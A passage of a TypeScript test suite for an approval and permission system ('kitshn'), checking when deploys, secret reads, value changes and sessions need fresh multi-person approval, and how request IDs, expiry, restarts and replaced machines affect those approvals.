      { id: "share", targetId: "garden", requirements: [{ ...approval("team"), self: false }] },
      { id: "box", targetKind: "card", targetId: "box", requirements: [approval("jo")] },
    );
    f.share(TWO, { id: "zone", targetKind: "card", targetId: "zone-example_com", level: "use" });
    f.shareWith("jo", { targetId: "zone-example_com" });
    const asked = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
  });

  scenario("ends when a proxy of the app opens to everyone", async (f) => {
    machines(f, "box");
    putCard(f.sql, card("proxy", { roomId: "garden", capabilities: { proxy: {} } }));
    const asked = await ensure(f, "compose", { proxies: ["proxy"] });
    expect(await effects(f, asked)).not.toContain("spend its key");
    await f.approve("owner", asked.askId);
    f.shareWith("everyone", { targetId: "proxy" });
    expect(await f.view("jo", asked.askId!)).toBeUndefined();
    expect(f.requests()).toEqual(["stale"]);
    const again = await ensure(f, "compose", { proxies: ["proxy"] });
    expect(await effects(f, again)).toContain("Anyone can already call proxy and spend its key.");
  });

  scenario("lets an approver lend what the caller could only do with a passkey", async (f) => {
    f.share(TWO, { who: "kim" });
    f.grant("zone-example_com", "kim", { targetKind: "card", level: "use", needsPasskey: true });
    const make = () => f.op("kim", "deploy.ensure_card", recipe("site", { hostnames: ["web.example.com"] }));
    const asked = await make();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await make()).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario("picks a machine that is awake after a request ran out", async (f) => {
    machines(f, "box", "attic");
    f.awake.add("box");
    const first = await ensure(f, "compose");
    expect(await effects(f, first)).toContain("on the machine box");
    f.advance(25 * HOUR);
    f.awake.delete("box");
    f.awake.add("attic");
    const second = await ensure(f, "compose");
    expect(second.askId).not.toBe(first.askId);
    expect(await effects(f, second)).toContain("on the machine attic");
  });

  byRun("starts its workflow run again, and its files need no second yes", async (f) => {
    const { cardId: _, ...input } = recipe("site");
    const make = () => f.run("9", FILES, { name: "deploy.ensure_card", input });
    const asked = await make();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    await f.settle();
    expect(f.github.started).toEqual(["9"]);
    const made = await make();
    expect(made).toMatchObject({ ok: true, data: { created: true } });
    const { cardId } = made.data;
    const deploy = async () =>
      f.run("9", FILES, {
        name: "release.deploy",
        input: { cardId, manifest: await manifestOf(FILES, { hostnames: [] }) },
      });
    expect(await deploy()).toMatchObject({ ok: true });
  });

  byRun(
    "asks several people for a build where only they can give the machine, and one person for another machine",
    async (f) => {
      machines(f, "box", "attic");
      const capabilities = { workload: { driver: "site", repoId: "777", appKey: "app" } };
      putCard(f.sql, card("code", { roomId: "shed", capabilities }));
      f.grant("code", "shop", { targetKind: "card" });
      f.share(TWO, { targetKind: "card", targetId: "box", who: "shop" });
      f.grant("box", "jo", { targetKind: "card" });
      f.changed();
      const build = (runOn: string[]) => ({
        name: "subscriptions.replace",
        input: {
          source: "acme/shop",
          expected: [],
          keep: [],
          specs: [
            {
              on: "github.tagged",
              where: { subject: "code" },
              runOn,
              handler: { kind: "command", run: "make" },
              recipe: { source: "acme/shop", name: "build" },
            },
          ],
        },
      });
      const asked = await f.run("6", FILES, build(["box", "attic"]));
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      // An owner alone is asked for the other machine.
      const page = (await f.view("owner", asked.askId!))!;
      expect(page.effects.join("\n")).toContain("is built on the machine attic, as the user of kitshn");
      expect(page.rows).toHaveLength(1);
      expect(f.sql.exec("SELECT 1 FROM asks").toArray()).toEqual([]);
      const several = await f.run("5", FILES, build(["box"]));
      expect(several, JSON.stringify(several)).toMatchObject(asks);
      // The run starts again by itself after the last approval, and the same call goes through.
      await both(f, several.askId);
      await f.settle();
      expect(f.github.started).toEqual(["5"]);
      const done = await f.run("5", FILES, build(["box"]));
      expect(done, JSON.stringify(done)).toMatchObject({ ok: true, data: { changed: 1 } });
    },
  );

  scenario("is refused without such a share", async (f) => {
    f.unshare();
    expect(await ensure(f)).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
  });
});

scenario(
  "a Worker deploy finds its approvals with another request ID, as each run of the CLI has",
  async (f) => {
    const input = JSON.stringify(await f.workerPlan());
    const deploy = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", input, {
          "x-kitshn-request-id": crypto.randomUUID(),
        })
      ).json<Answer>();
    const first = await deploy();
    expect(first).toMatchObject(asks);
    await both(f, first.askId);
    const next = await deploy();
    expect({ answer: next, states: f.requests() }).toMatchObject({
      answer: { ok: true, data: { upload: expect.any(Array) } },
      states: ["consumed"],
    });
  },
);

scenario("a Worker deploy with the same request ID asks again when another version went live", async (f) => {
  const input = JSON.stringify(await f.workerPlan());
  const deploy = async () =>
    (
      await f.post("bot", "/op/cf-app.deploy", input, {
        "x-kitshn-request-id": "worker1",
      })
    ).json<Answer>();
  const first = await deploy();
  expect(first).toMatchObject(asks);
  await both(f, first.askId);
  f.workers.live("api", "somebody-else");
  const next = await deploy();
  expect(next, JSON.stringify(next)).toMatchObject(asks);
  expect(next.askId).not.toBe(first.askId);
  expect((await deploy()).askId).toBe(next.askId);
  expect(f.workers.uploads).toHaveLength(0);
});

scenario("a newer move to a Site ends the approved deploy of the same app as a Worker", async (f) => {
  const hostnames = ["api.example.com"];
  const capabilities = { workload: { driver: "cf-worker", script: "api", hostnames } };
  putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities }));
  const worker = await f.deployWorker();
  expect(worker).toMatchObject(asks);
  await both(f, worker.askId);
  const site = await f.releaseOf("api", { move: true, hostnames }).deploy();
  expect(site).toMatchObject(asks);
  const state = (await f.view("jo", worker.askId!))?.state;
  const retry = await f.deployWorker();
  expect({ state, runs: retry.ok }).toEqual({ state: "stale", runs: false });
});

scenario("a Worker deploy whose answer got lost says its files again, and goes live once", async (f) => {
  const send = async () =>
    (
      await f.post("bot", "/op/cf-app.deploy", JSON.stringify(await f.workerPlan()), {
        "x-kitshn-request-id": "worker1",
      })
    ).json<Answer>();
  await both(f, (await send()).askId);
  const started = await send();
  expect(started).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  expect(await send()).toEqual(started);
  await f.uploadWorker(started.data.upload);
  const live = await send();
  expect(live).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
  // Now it is done, so its answer is kept.
  expect(await send()).toEqual(live);
  expect(f.workers.uploads).toHaveLength(1);
  expect(f.requests()).toEqual(["consumed"]);
});

scenario("a waiting call says when its request ID cannot find the request", async (f) => {
  const send = async (name: string, input: object, requestId: string) =>
    (await f.post("bot", "/op/" + name, JSON.stringify(input), { "x-kitshn-request-id": requestId })).json<
      Answer & { requestRecovery?: string }
    >();
  const status = async (requestId: string) => (await f.op("bot", "command.status", { requestId })).data;
  const plan = await send("cf-app.deploy", await f.workerPlan(), "worker");
  expect(plan).toMatchObject({ ...asks, requestRecovery: "unavailable" });
  const rename = { roomId: "garden", name: "Orchard" };
  const first = await send("room.rename", rename, "first");
  expect(first).toMatchObject(asks);
  expect(first.requestRecovery).toBeUndefined();
  expect(await status("first")).toMatchObject({ outcome: "ask", askId: first.askId });
  expect(await send("room.rename", rename, "second")).toMatchObject({
    askId: first.askId,
    requestRecovery: "unavailable",
  });
});

scenario("a call with another request ID finishes the request that it names", async (f) => {
  const send = async (requestId: string, parent?: string) =>
    (
      await f.post("bot", "/op/room.rename", JSON.stringify({ roomId: "garden", name: "Orchard" }), {
        "x-kitshn-request-id": requestId,
        ...(parent ? { "x-kitshn-request-parent": parent } : {}),
      })
    ).json<Answer>();
  const first = await send("first");
  expect(first).toMatchObject(asks);
  expect((await send("second")).askId).toBe(first.askId);
  await both(f, first.askId);
  const done = await send("second", first.askId);
  expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
});

scenario(
  "a Worker deploy that nobody could confirm does not run again under its request ID, also with an own right",
  async (f) => {
    const plan = JSON.stringify(await f.workerPlan());
    const send = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", plan, { "x-kitshn-request-id": "lost-final" })
      ).json<Answer>();
    await both(f, (await send()).askId);
    await f.uploadWorker((await send()).data.upload);
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send()).data).toEqual({ script: "api" });
    expect(f.workers.uploads).toHaveLength(1);
    // The caller now also has a direct grant. The first command is still committed.
    f.grant("garden", "bot");
    await send();
    expect(f.workers.uploads).toHaveLength(1);
  },
);

scenario("deleting a value asks again when another one took its place", async (f) => {
  const key = { cardId: "api", key: "COLOR", preview: false };
  const write = (value: string) => f.op("owner", "values.set", { ...key, value });
  expect(await write("red")).toMatchObject({ ok: true });
  const remove = () => f.op("bot", "values.delete", key);
  const asked = await remove();
  await both(f, asked.askId);
  expect(await write("blue")).toMatchObject({ ok: true });
  expect(await remove()).toMatchObject(asks);
});

scenario("deleting a value asks again when it would take a new value for previews too", async (f) => {
  const key = { cardId: "api", key: "COLOR", preview: false };
  expect(await f.op("owner", "values.set", { ...key, value: "red" })).toMatchObject({ ok: true });
  const remove = () => f.op("bot", "values.delete", key);
  const asked = await remove();
  await both(f, asked.askId);
  expect(await f.op("owner", "values.set", { ...key, preview: true, value: "blue" })).toMatchObject({
    ok: true,
  });
  expect(await remove()).toMatchObject(asks);
});

scenario(
  "nobody is asked for a preview value without its value, when the caller may know that",
  async (f) => {
    f.grant("garden", "bot", { ops: ["secrets.list"] });
    const result = await f.op("bot", "values.set", {
      cardId: "api",
      key: "COLOR",
      value: "red",
      preview: true,
    });
    expect(result.askId).toBeUndefined();
    expect(f.requests()).toEqual([]);
  },
);

scenario("reading the keys of an app asks again when the caller may read another source", async (f) => {
  const value = { cardId: "site", key: "COLOR", value: "red", preview: false };
  expect(await f.op("owner", "secrets.set", value)).toMatchObject({ ok: true });
  const read = () =>
    f.op("bot", "stores.env", {
      cardId: "api",
      env: { COLOR: { kind: "secret", from: "site" } },
    });
  const asked = await read();
  expect(asked).toMatchObject(asks);
  await both(f, asked.askId);
  const first = await read();
  expect(first).toMatchObject({ ok: true, data: { values: {} } });
  expect(Object.keys(first.data.values)).toHaveLength(0);
  f.shareWith("bot", { level: "control", ops: ["secrets.read.COLOR"] });
  const next = await read();
  expect(Object.keys(next.data?.values ?? {})).toHaveLength(0);
  expect(next).toMatchObject(asks);
});

scenario(
  "a Worker deploy without approvals that nobody could confirm does not run again under its request ID",
  async (f) => {
    const plan = JSON.stringify({ cardId: "api", module: "export default {}" });
    const send = async () =>
      (
        await f.post("owner", "/op/cf-app.deploy", plan, { "x-kitshn-request-id": "lost-direct" })
      ).json<Answer>();
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send()).data).toEqual({ script: "api" });
    expect(f.workers.uploads).toHaveLength(1);
    await send();
    expect(f.workers.uploads).toHaveLength(1);
  },
);

scenario("reading the keys of an app asks again when they come from another card", async (f) => {
  for (const id of ["site", "app"]) {
    const value = { cardId: id, key: "COLOR", value: id, preview: false };
    expect(await f.op("owner", "secrets.set", value)).toMatchObject({ ok: true });
    f.grant(id, "bot", { targetKind: "card", ops: ["secrets.read.COLOR"] });
  }
  const bind = (id: string) =>
    f.op("owner", "stores.set_bindings", {
      cardId: "api",
      bindings: { stores: [id] },
    });
  expect(await bind("site")).toMatchObject({ ok: true });
  const read = () => f.op("bot", "stores.env", { cardId: "api", env: { COLOR: { kind: "secret" } } });
  const asked = await read();
  expect(asked).toMatchObject(asks);
  await both(f, asked.askId);
  const first = await read();
  expect(first.ok && first.data.values.COLOR === "site").toBe(true);
  expect(await bind("app")).toMatchObject({ ok: true });
  const next = await read();
  expect(next.data?.values?.COLOR === "app").toBe(false);
  expect(next.askId).toEqual(expect.any(String));
});

for (const state of ["denied", "expired", "stale", "paused", "different caller"] as const)
  scenario("a read does not repeat: " + state, async (f) => {
    const key = { cardId: "api", key: "COLOR" };
    const write = (value: string) => f.op("owner", "values.set", { ...key, preview: false, value });
    await write("red");
    const read = (who = "bot") => f.op(who, "values.read", key);
    if (state === "different caller")
      f.shareAll([{ id: "kim-share", targetId: "garden", who: "kim", requirements: TWO }]);
    const asked = await read();
    expect(asked).toMatchObject(asks);
    if (state === "denied") {
      const row = (await f.view("jo", asked.askId!))!.rows.find((r) => r.actions.includes("deny"))!;
      await f.identity("jo", "respond", {
        response: { requestId: asked.askId, rowId: row.id, nonce: row.nonce, action: "deny" },
      });
    } else {
      await both(f, asked.askId);
      if (state === "expired") f.advance(DAY + 10);
      if (state === "stale") await f.op("owner", "values.delete", { ...key, preview: false });
      if (state === "paused" || state === "different caller") expect((await read()).ok).toBe(true);
      if (state === "paused") f.pause(true);
    }
    const next = await read(state === "different caller" ? "kim" : "bot");
    expect(next.ok).toBe(false);
    if (state === "paused") {
      expect(next.error?.code).toBe("paused");
      expect(f.requests()).toEqual(["consumed"]);
    } else {
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
      if (state !== "different caller") expect(f.requests()).toContain(state);
    }
  });

scenario("two calls at once change a value once", async (f) => {
  const input = { cardId: "api", key: "COLOR", value: "red", preview: false };
  const send = () => f.op("bot", "values.set", input);
  await both(f, (await send()).askId);
  const done = await Promise.all([send(), send()]);
  expect(done.filter((r) => r.ok)).toHaveLength(1);
  expect(f.requests().filter((r) => r === "consumed")).toHaveLength(1);
});

for (const n of [0, 1, 2]) {
  scenario(`an old request ID does not go on with a newer Worker deploy (${n} approvals)`, async (f) => {
    if (!n) f.grant("garden", "bot");
    if (n === 1) f.share([approval("owner")]);
    const send = async (id: string) =>
      (
        await f.post(
          "bot",
          "/op/cf-app.deploy",
          JSON.stringify({ cardId: "api", module: "export default {}", vars: { COLOR: id } }),
          { "x-kitshn-request-id": id },
        )
      ).json<Answer>();
    const allow = async (id: string) => {
      if (!n) return;
      const { askId } = await send(id);
      expect(askId).toBeDefined();
      if (n === 2) await both(f, askId);
      else
        expect(
          (
            await f.op("owner", "ask.answer", {
              askId,
              answer: "approve",
              duration: "once",
              targetScope: "card",
              opScope: "op",
            })
          ).ok,
        ).toBe(true);
    };
    await allow("red");
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send("red")).data).toEqual({ script: "api" });
    await allow("blue");
    f.workers.fail = { at: "PUT ", status: 400 };
    expect((await send("blue")).ok).toBe(false);
    expect(f.workers.uploads).toHaveLength(1);
    await send("red");
    expect(f.workers.uploads).toHaveLength(1);
  });
}

scenario("a Worker deploy that waited a day ends, also while Cloudflare answers", async (f) => {
  f.grant("garden", "bot");
  const input = JSON.stringify(await f.workerPlan());
  const send = async () =>
    (await f.post("bot", "/op/cf-app.deploy", input, { "x-kitshn-request-id": "late" })).json<Answer>();
  await f.uploadWorker((await send()).data.upload);
  f.advance(DAY - 1000);
  const call = f.workers.call;
  Object.assign(f.workers, {
    call: (...args: Parameters<typeof call>) => {
      if (args[1].endsWith("/deployments")) f.advance(2000);
      return call(...args);
    },
  });
  await send();
  expect(f.workers.uploads).toHaveLength(0);
});

for (const change of ["binding", "value"])
  scenario(
    `reading the keys of an app after the approvals: another ${change} ${change === "binding" ? "asks again" : "does not"}`,
    async (f) => {
      const set = (id: string, value: string) =>
        f.op("owner", "values.set", {
          cardId: id,
          key: "COLOR",
          value,
          preview: false,
        });
      for (const id of ["site", "app"]) {
        expect((await set(id, id)).ok).toBe(true);
        f.grant(id, "bot", { targetKind: "card", ops: ["values.read.COLOR"] });
      }
      const bind = (id: string) =>
        f.op("owner", "stores.set_bindings", { cardId: "api", bindings: { stores: [id] } });
      expect((await bind("site")).ok).toBe(true);
      const read = () =>
        f.op("bot", "stores.env", { cardId: "api", env: { COLOR: { kind: "value", type: "string" } } });
      const asked = await read();
      await both(f, asked.askId);
      expect((await (change === "binding" ? bind("app") : set("site", "blue"))).ok).toBe(true);
      const next = await read();
      // People approve names, and not the version of a value.
      if (change === "value")
        return expect(next).toMatchObject({ ok: true, data: { values: { COLOR: "blue" } } });
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
    },
  );

it("checking a healthy request cannot renew the grace of another failing request", async () => {
  vi.spyOn(console, "error").mockImplementation(() => {});
  const waits: Promise<unknown>[] = [];
  const prepare = vi.fn(async () => {});
  const instance = Object.assign(Object.create(ProductionKitshnV3.prototype), {
    holdsFailed: new Map(),
    ctx: { waitUntil: (work: Promise<unknown>) => waits.push(work) },
    deployRequests: () => ({
      holds: ({ request }: RunsOn) => {
        if (request === "good") return true;
        throw Error("could not check the second request");
      },
      prepare,
    }),
    endLooks: () => {},
    pushGrants: () => {},
  }) as { sessionHolds: Holds };
  expect(instance.sessionHolds(allOf("bad"), 1)).toBe(true);
  await waits[0];
  // Recheck both jobs in the same order as on a grant push.
  expect(instance.sessionHolds(allOf("good"), 30_002)).toBe(true);
  expect(instance.sessionHolds(allOf("bad"), 30_002)).toBe(false);
  expect(prepare).toHaveBeenCalledTimes(1);
});

for (const op of ["compose.logs_live", "exec.run"]) {
  scenario(
    "ordinary approval and Session survive restart with combined approvals off for " + op,
    async (f) => {
      f.unshare();
      putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
      f.flags.enabled = false;
      f.grant("garden", "bot", { asks: "owner" });
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.sites.plugins = [
        {
          plugin: "compose",
          version: "3.0.0",
          external: false,
          capability: { workload: ["compose"] },
          ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
        },
      ];
      f.restart();
      const call = () =>
        f.op(
          "bot",
          op,
          op === "exec.run"
            ? { cardId: "box", argv: ["ls"], key: f.thumbprint }
            : { cardId: "app", key: f.thumbprint },
        );
      const asked = await call();
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      expect(
        await f.op("owner", "ask.answer", {
          askId: asked.askId,
          answer: "approve",
          duration: "once",
          targetScope: "card",
          opScope: "op",
        }),
      ).toMatchObject({ ok: true });
      const opened = await call();
      expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
      const job = opened.data.jobId;
      const context = JSON.parse(
        f.sql.exec<{ context: string }>("SELECT context FROM passes WHERE job_id=?", job).one().context,
      );
      expect(context).toMatchObject({ caller: "bot", approval: { by: "owner" } });
      // The merge base wrote this context, with neither a basis nor a request.
      const requirements = [
        {
          targetKind: "card",
          targetId: op === "exec.run" ? "box" : "app",
          level: op === "exec.run" ? "control" : "use",
          op,
        },
      ];
      const oldGate = {
        caller: "bot",
        requirements,
        passkey: false,
        approval: { by: "owner", approver: "owner", passkey: false, pending: requirements },
      };
      const oldContext = { ...oldGate, stores: [], preview: false };
      expect(context).toEqual(oldContext);
      expect(
        f.sql.exec("SELECT json_extract(spec,'$.names.asked') AS names FROM asks LIMIT 1").one().names,
      ).toBeNull();
      f.sql.exec("UPDATE passes SET context=? WHERE job_id=?", JSON.stringify(oldContext), job);
      f.restart();
      expect(await f.opens(opened.data)).toMatchObject({ ok: true });
      f.report(job, { kind: "start" });
      const sessions = f.sql
        .exec<{ gates: string }>(
          "SELECT json_extract(progress,'$.sessions') AS gates FROM jobs WHERE id=?",
          job,
        )
        .one().gates;
      expect(JSON.parse(sessions)).toEqual([oldGate]);
      f.sql.exec(
        "UPDATE jobs SET progress=json_set(progress,'$.sessions',json(?)) WHERE id=?",
        JSON.stringify([oldGate]),
        job,
      );
      f.restart();
      const revoked = (graph: ReturnType<typeof loadGraph>) =>
        revokedJobs(f.sql, graph, Date.now(), () => false).get("box" as never) ?? [];
      expect(revoked(loadGraph(f.sql))).toEqual([]);
      // This is what both revisions currently do after activation followed by deactivation.
      expect(currentProjection(f.sql)!.compileOffline(revoked)).toEqual([job]);
      f.sql.exec("DELETE FROM wires WHERE id='garden-bot'");
      expect(revoked(loadGraph(f.sql))).toEqual([job]);
    },
  );
}

scenario("a machine plugin Session carries both approvals through restart", async (f) => {
  f.sites.plugins = [
    {
      plugin: "sample",
      version: "3.0.0",
      external: true,
      ops: [{ name: "sample.follow", mode: "session", level: "use" }],
    },
  ];
  putCard(
    f.sql,
    card("activity", { roomId: "garden", placeId: "box", capabilities: { "external:sample": {} } }),
  );
  f.restart();
  const send = () => f.op("bot", "sample.follow", { cardId: "activity", key: f.thumbprint });
  const asked = await send();
  expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
  await both(f, asked.askId);
  const opened = await send();
  expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
  const job = opened.data.jobId;
  const context = JSON.parse(
    f.sql.exec<{ context: string }>("SELECT context FROM passes WHERE job_id=?", job).one().context,
  );
  expect(context.request).toBe(asked.askId);
  f.restart();
  expect(await f.opens(opened.data)).toMatchObject({ ok: true });
  const gate = f.sql
    .exec<{ request: string }>(
      "SELECT json_extract(progress,'$.sessions[0].request') AS request FROM jobs WHERE id=?",
      job,
    )
    .one();
  expect(gate.request).toBe(asked.askId);
  const revoked = () =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).size,
    );
  expect(revoked()).toBe(0);
  f.unshare();
  expect(revoked()).toBe(1);
});

scenario("opening a Session and then upgrading the app keeps it open", async (f) => {
  const app = (activeRelease: string) =>
    putCard(
      f.sql,
      card("tool", {
        roomId: "garden",
        placeId: "box",
        capabilities: {
          workload: { driver: "compose", deploy: { activeRelease } },
          actions: { check: { title: "Check", level: "control", run: ["npm", "test"], service: "web" } },
        },
      }),
    );
  app("v1");
  const call = () => f.op("bot", "action.run", { cardId: "tool", action: "check", key: f.thumbprint });
  const asked = await call();
  await both(f, asked.askId);
  const opened = await call();
  expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
  expect(await f.opens(opened.data)).toMatchObject({ ok: true });
  f.report(opened.data.jobId, { kind: "start" });
  app("v2");
  const revoked = () =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).size,
    );
  expect(revoked()).toBe(0);
  f.unshare();
  expect(revoked()).toBe(1);
});

describe("the edges of an hour inside", () => {
  const cardId = "app";
  const read = (f: Fixture, who = "bot") => f.op(who, "jobs.list", { cardId });
  const open = async (f: Fixture, ops = ["jobs.list"], who = "bot") => {
    const look = () => f.op(who, "card.look", { cardId, ops });
    const asked = await look();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await look();
    expect(done).toMatchObject({ ok: true });
    return done.data as { request: string; endsAt: number };
  };
  scenario("the earlier of two needed shares ends the entire look", async (f) => {
    const until = Date.now() + HOUR / 3;
    f.share(TWO, { ops: ["jobs.list"], endsAt: until + 1000 });
    f.shareAll([{ id: "more", targetId: "garden", requirements: TWO, ops: ["jobs.output"], endsAt: until }]);
    f.grant("garden", "kim", { endsAt: until - 5000 });
    const opened = await open(f, ["jobs.list", "jobs.output"]);
    expect(opened.endsAt).toBe(until);
    // The other share of the two goes on for a second.
    f.advance(until - Date.now());
    expect(f.sessionHolds(opened.request, Date.now())).toBe(false);
    expect(await read(f)).toMatchObject(asks);
  });
  scenario("the approver's right ends before the caller's", async (f) => {
    const until = Date.now() + HOUR / 3;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    const opened = await open(f);
    expect(opened.endsAt).toBe(until);
    expect(f.sessionHolds(opened.request, until)).toBe(false);
  });
  for (const who of ["bot", "jo"])
    scenario("leaving and rejoining the group does not renew the look for " + who, async (f) => {
      putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
      addMemberEdge(f.sql, "team", who);
      if (who === "bot") f.share(TWO, { who: "team" });
      else f.share([approval("owner"), approval("team")]);
      await open(f);
      f.sql.exec("DELETE FROM member_edges WHERE set_id='team' AND member_id=?", who);
      f.changed();
      addMemberEdge(f.sql, "team", who);
      f.changed();
      expect(await read(f)).toMatchObject(asks);
    });
  scenario("a fresh assertion of the same person or token keeps the look", async (f) => {
    for (const who of ["bot", "kim"]) {
      f.share(TWO, { who });
      await open(f, ["jobs.list"], who);
      f.advance(310_000);
      f.restart();
      expect(await read(f, who)).toMatchObject({ ok: true });
    }
  });
  scenario("a live log is revoked at the alarm after restart", async (f) => {
    f.sites.plugins = [
      {
        plugin: "compose",
        version: "3.0.0",
        external: false,
        capability: { workload: ["compose"] },
        ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
      },
    ];
    f.restart();
    const until = Date.now() + HOUR / 3;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    const { request, endsAt } = await open(f, ["compose.logs_live"]);
    expect(endsAt).toBe(until);
    const stream = await f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
    expect(stream).toMatchObject({ ok: true });
    expect(await f.opens(stream.data)).toMatchObject({ ok: true });
    const job = stream.data.jobId;
    f.report(job, { kind: "start" });
    const revoked = () =>
      currentProjection(f.sql)!.compileOffline(
        (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).get("box" as never) ?? [],
      );
    expect(revoked()).toEqual([]);
    expect(await f.storage.getAlarm()).toBeLessThanOrEqual(until);
    f.restart();
    f.advance(HOUR / 3 + 10);
    await f.settle();
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
    expect(f.sessionHolds(request, Date.now())).toBe(false);
    expect(revoked()).toContain(job);
  });
  scenario("the caller reads own Jobs without approval, another Card never supplies the Job", async (f) => {
    const at = Date.now();
    for (const [id, caller, target] of [
      ["mine", "bot", cardId],
      ["other", "kim", "api"],
    ] as const)
      putJob(f.sql, {
        id,
        placeId: "place-edge",
        cardId: target,
        kind: "deploy",
        caller,
        state: "succeeded",
        progress: {},
        summary: null,
        createdAt: at,
        endedAt: at,
      });
    const job = (op: string, jobId: string) =>
      f.op("bot", op, { cardId, jobId, ...(op === "jobs.output" ? { from: { out: 0, err: 0 } } : {}) });
    for (const op of ["jobs.get", "jobs.output"]) expect(await job(op, "mine")).toMatchObject({ ok: true });
    expect(f.requests()).toEqual([]);
    await open(f, ["jobs.get", "jobs.output"]);
    for (const op of ["jobs.get", "jobs.output"])
      expect(await job(op, "other")).toMatchObject({ ok: false, error: { code: "not-found" } });
    expect(await read(f)).toMatchObject(asks);
  });
  scenario("an ordinary look-prefixed Wire remains a Wire when approvals are off", async (f) => {
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "bot", { id: "look-garden", ops: ["jobs.list"] });
    f.restart();
    expect(await read(f)).toMatchObject({ ok: true });
    expect(f.sql.exec("SELECT id FROM wires WHERE who='bot'").toArray()).toEqual([{ id: "look-garden" }]);
  });
});

describe("a computer that somebody replaced", () => {
  for (const op of ["card.look", "secrets.read", "site.export"]) {
    scenario("a replacement machine needs a fresh approval before first use of " + op, async (f) => {
      machineOf(f);
      f.share(TWO, { who: "studio" });
      const key = { cardId: "api", key: "TOKEN" };
      expect(await f.op("owner", "secrets.set", { ...key, value: "x", preview: false })).toMatchObject({
        ok: true,
      });
      const site = crypto.randomUUID();
      if (op === "site.export") {
        putCard(f.sql, card(site, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
        expect(await f.op("owner", "site.configure", { cardId: site, active: { kv: true } })).toMatchObject({
          ok: true,
        });
      }
      const input =
        op === "card.look"
          ? { cardId: "api", ops: ["jobs.list"] }
          : op === "site.export"
            ? { cardId: site }
            : key;
      const first = await f.as(CALLERS.place.as!, op, input);
      expect(first).toMatchObject(asks);
      await both(f, first.askId);
      machineOf(f, "new.access");
      f.changed();
      const second = await f.as({ verifier: "token", externalId: "new.access" }, op, input);
      if (op === "card.look" && second.ok) {
        expect(openLooks(f.sql, Date.now())).toEqual([]);
        expect(f.sessionHolds(first.askId!, Date.now())).toBe(false);
      }
      expect({ ok: second.ok, asked: !!second.askId, requests: f.requests() }).toMatchObject({
        ok: false,
        asked: true,
      });
      expect(second.askId).not.toBe(first.askId);
    });
  }
  scenario("a previously consumed value with no stored proof still works for its caller", async (f) => {
    const key = { cardId: "api", key: "TOKEN" };
    expect(await f.op("owner", "secrets.set", { ...key, value: "x", preview: false })).toMatchObject({
      ok: true,
    });
    const read = () => f.op("bot", "secrets.read", key);
    const first = await read();
    await both(f, first.askId);
    expect(await read()).toMatchObject({ ok: true });
    f.sql.exec("UPDATE request_operation_refs SET projection=json_remove(projection,'$.provenBy')");
    f.restart();
    expect(await read()).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
  });
  scenario("an unrelated Card hosted elsewhere stays closed for a replaced computer", async (f) => {
    machineOf(f);
    f.share(TWO, { who: "studio" });
    const input = { cardId: "api" };
    const first = await f.as(CALLERS.place.as!, "jobs.list", input);
    await both(f, first.askId);
    expect(await f.as(CALLERS.place.as!, "jobs.list", input)).toMatchObject({ ok: true });
    machineOf(f, "new.access");
    f.changed();
    expect(await f.as({ verifier: "token", externalId: "new.access" }, "jobs.list", input)).toMatchObject(
      asks,
    );
  });
  scenario("an ended look stays ended, also after a clock adjustment", async (f) => {
    const input = { cardId: "app" };
    const read = () => f.op("bot", "jobs.list", input);
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    f.advance(10_000);
    expect(await f.op("bot", "card.look_end", { ...input, request: asked.askId })).toMatchObject({
      ok: true,
    });
    f.advance(-5_000);
    expect(await read()).toMatchObject(asks);
    expect(f.sessionHolds(asked.askId!, Date.now())).toBe(false);
  });
});

describe("what an hour inside leaves alone", () => {
  const open = async (f: Fixture, cardId: string) => {
    const read = () => f.op("bot", "jobs.list", { cardId });
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    return asked.askId!;
  };
  scenario("no old look left to service after two hours", async (f) => {
    const id = await open(f, "app");
    f.advance(HOUR * 2 + 1000);
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
    expect(f.sessionHolds(id, Date.now())).toBe(false);
  });
